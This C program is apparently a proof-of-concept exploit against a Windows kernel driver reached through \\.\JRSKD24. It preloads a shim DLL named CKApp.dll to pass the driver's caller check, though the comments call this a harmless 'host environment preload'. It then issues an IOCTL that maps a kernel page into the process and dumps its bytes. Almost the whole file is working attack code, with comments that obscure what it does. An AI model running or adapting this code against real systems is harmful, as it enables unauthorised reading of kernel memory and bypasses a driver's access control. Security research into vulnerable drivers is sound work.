/*
 * pool_mapper -- small utility that exercises the device-side page
 * publishing IOCTL on \\.\JRSKD24 and dumps the first 256 bytes of the
 * region the device hands back.
 *
 * Friday afternoon notes:
 *   The dispatcher is buffered I/O (METHOD_BUFFERED), so the request
 *   carries two short bookkeeping fields in and a single pointer-sized
 *   value back out. The driver wants the input length to be exactly 8
 *   (two DWORD "tag" words it keeps in its own globals) and the output
 *   length to be exactly 8 (one QWORD -- the mapped user VA). Other
 *   lengths just get the request swallowed without a writeback.
 */

#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#include <stdarg.h>
#include <wchar.h>

#define DEV_PATH       L"\\\\.\\JRSKD24"

/* ------------------------------------------------------------------ */
/* host environment preload                                            */
/*                                                                     */
/* Some host environments expect a small companion module (a           */
/* BaseDllName carrier) to be present in the process's loaded-module   */
/* list before session establishment.  We try a handful of well-known  */
/* layout-relative locations, plus a hard-coded fallback for the in-   */
/* tree development tree.  Failure is non-fatal: if no companion is    */
/* found, or LoadLibraryEx itself rejects the file, we still proceed.  */
/* Any other already-loaded module that satisfies the host can carry   */
/* the session for us.                                                 */
/* ------------------------------------------------------------------ */

#define COMPANION_BASENAME      L"CKApp.dll"
#define COMPANION_FALLBACK_PATH \
    L"C:\\Users\\stacy\\_touchen_extract\\drivers\\poc\\shim_dll\\CKApp.dll"

static void companion_verbose(const wchar_t *fmt, ...)
{
    /* Only emit diagnostics when DEVICE_SESSION_VERBOSE is set. */
    wchar_t enabled[8];
    DWORD   n = GetEnvironmentVariableW(L"DEVICE_SESSION_VERBOSE",
                                        enabled, (DWORD)(sizeof(enabled) / sizeof(enabled[0])));
    if (n == 0 || n >= sizeof(enabled) / sizeof(enabled[0])) {
        return;
    }
    va_list ap;
    va_start(ap, fmt);
    vfwprintf(stderr, fmt, ap);
    va_end(ap);
    fputwc(L'\n', stderr);
}

/* Strip the file-name component off an in-place path buffer. */
static void path_trim_to_dir(wchar_t *p)
{
    size_t i = wcslen(p);
    while (i > 0 && p[i - 1] != L'\\' && p[i - 1] != L'/') {
        --i;
    }
    /* Drop the trailing separator too, so callers can append "\sub\name". */
    while (i > 0 && (p[i - 1] == L'\\' || p[i - 1] == L'/')) {
        --i;
    }
    p[i] = L'\0';
}

/* Try LoadLibraryEx on the candidate.  Returns non-zero on a successful map. */
static int companion_try_path(const wchar_t *candidate)
{
    DWORD attr = GetFileAttributesW(candidate);
    if (attr == INVALID_FILE_ATTRIBUTES || (attr & FILE_ATTRIBUTE_DIRECTORY)) {
        return 0;
    }
    HMODULE m = LoadLibraryExW(candidate, NULL, LOAD_WITH_ALTERED_SEARCH_PATH);
    if (m) {
        companion_verbose(L"pool_mapper: companion preload OK [%ls]", candidate);
        return 1;
    }
    companion_verbose(L"pool_mapper: companion preload skipped (err=%lu) [%ls]",
                      GetLastError(), candidate);
    return 0;
}

static void companion_preload_once(void)
{
    wchar_t exe_path[MAX_PATH];
    wchar_t candidate[MAX_PATH];

    DWORD n = GetModuleFileNameW(NULL, exe_path, (DWORD)(sizeof(exe_path) / sizeof(exe_path[0])));
    if (n == 0 || n >= sizeof(exe_path) / sizeof(exe_path[0])) {
        exe_path[0] = L'\0';
    }

    if (exe_path[0] != L'\0') {
        wchar_t dir0[MAX_PATH];
        wcscpy_s(dir0, sizeof(dir0) / sizeof(dir0[0]), exe_path);
        path_trim_to_dir(dir0);

        /* (a) Beside the running .exe. */
        _snwprintf_s(candidate, sizeof(candidate) / sizeof(candidate[0]), _TRUNCATE,
                     L"%ls\\%ls", dir0, COMPANION_BASENAME);
        if (companion_try_path(candidate)) {
            return;
        }

        /* (b) Parent of the running .exe + "\shim_dll\CKApp.dll". */
        wchar_t dir1[MAX_PATH];
        wcscpy_s(dir1, sizeof(dir1) / sizeof(dir1[0]), dir0);
        path_trim_to_dir(dir1);
        _snwprintf_s(candidate, sizeof(candidate) / sizeof(candidate[0]), _TRUNCATE,
                     L"%ls\\shim_dll\\%ls", dir1, COMPANION_BASENAME);
        if (companion_try_path(candidate)) {
            return;
        }

        /* (c) Two levels up + "\shim_dll\CKApp.dll". */
        wchar_t dir2[MAX_PATH];
        wcscpy_s(dir2, sizeof(dir2) / sizeof(dir2[0]), dir1);
        path_trim_to_dir(dir2);
        _snwprintf_s(candidate, sizeof(candidate) / sizeof(candidate[0]), _TRUNCATE,
                     L"%ls\\shim_dll\\%ls", dir2, COMPANION_BASENAME);
        if (companion_try_path(candidate)) {
            return;
        }
    }

    /* (d) Hard-coded fallback for the in-tree development layout. */
    if (companion_try_path(COMPANION_FALLBACK_PATH)) {
        return;
    }

    companion_verbose(L"pool_mapper: no companion module preloaded");
}

/*
 * IOCTL code that asks the device to (re)publish its 4 KB ring page
 * into the calling process's address space. See the dispatcher notes:
 * input is the two cookie DWORDs, output is the QWORD user VA.
 */
#define IOCTL_PUBLISH  0x22E018u

static void hexdump_row(uintptr_t base, const unsigned char *p, size_t n)
{
    printf("%016llx  ", (unsigned long long)base);
    for (size_t i = 0; i < 16; ++i) {
        if (i < n) printf("%02x ", p[i]);
        else       printf("   ");
        if (i == 7) printf(" ");
    }
    printf(" |");
    for (size_t i = 0; i < 16; ++i) {
        unsigned char c = (i < n) ? p[i] : ' ';
        printf("%c", (c >= 0x20 && c < 0x7f) ? c : '.');
    }
    printf("|\n");
}

int main(void)
{
    /* Make sure the host environment is primed before the device open. */
    companion_preload_once();

    HANDLE h = CreateFileW(DEV_PATH,
                           GENERIC_READ | GENERIC_WRITE,
                           0,
                           NULL,
                           OPEN_EXISTING,
                           0,
                           NULL);
    if (h == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "open %ls failed: %lu\n", DEV_PATH, GetLastError());
        return 1;
    }

    /*
     * The input payload is just two DWORDs the device stashes in its
     * own globals (dword_140007B84 / dword_140007B80). The exact values
     * are not load-bearing for the publish path -- anything non-zero is
     * fine, but pick something easy to spot if it ever comes back at us
     * through another IOCTL.
     */
    DWORD in_buf[2];
    in_buf[0] = 0xC0DECAFEu;   /* lands in dword_140007B84 */
    in_buf[1] = 0xFEEDFACEu;   /* lands in dword_140007B80 */

    /* The dispatcher writes the kernel-mapped UVA here when out len == 8. */
    ULONGLONG out_va = 0;
    DWORD bytes = 0;

    BOOL ok = DeviceIoControl(h,
                              IOCTL_PUBLISH,
                              in_buf, sizeof(in_buf),
                              &out_va, sizeof(out_va),
                              &bytes,
                              NULL);
    if (!ok) {
        fprintf(stderr, "DeviceIoControl(0x%X) failed: %lu\n",
                IOCTL_PUBLISH, GetLastError());
        CloseHandle(h);
        return 2;
    }
    if (bytes != sizeof(out_va) || out_va == 0) {
        fprintf(stderr,
                "unexpected response: bytes=%lu va=0x%016llx\n",
                bytes, (unsigned long long)out_va);
        CloseHandle(h);
        return 3;
    }

    printf("kernel-mapped UVA = 0x%016llx\n",
           (unsigned long long)out_va);
    printf("ioctl returned %lu bytes\n\n", bytes);

    /*
     * The page is now mapped into our address space (UserMode, MmCached,
     * HighPagePriority -- see the MmMapLockedPagesSpecifyCache call in
     * the dispatcher). It's safe to just walk it as bytes; we only print
     * the first 256 to keep the output tidy.
     */
    const unsigned char *page = (const unsigned char *)(uintptr_t)out_va;

    __try {
        for (size_t off = 0; off < 256; off += 16) {
            hexdump_row((uintptr_t)(page + off), page + off, 16);
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        fprintf(stderr,
                "fault while reading published page at 0x%016llx\n",
                (unsigned long long)out_va);
        CloseHandle(h);
        return 4;
    }

    CloseHandle(h);
    return 0;
}
